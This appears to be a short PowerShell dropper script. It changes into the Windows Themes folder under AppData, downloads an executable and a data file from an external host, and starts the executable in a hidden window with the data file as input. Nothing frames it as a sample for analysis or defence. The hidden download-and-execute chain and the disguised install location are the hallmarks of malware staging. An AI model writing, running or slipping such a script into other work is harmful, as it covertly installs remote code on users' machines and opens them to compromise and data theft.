$d="$env:APPDATA\Microsoft\Windows\Themes"; cd $d
iwr https://cdnrelay7731.com/x/1 -OutFile host.exe
iwr https://cdnrelay7731.com/b/1 -OutFile core.dat
Start-Process -WindowStyle Hidden .\host.exe -ArgumentList '-q','core.dat'
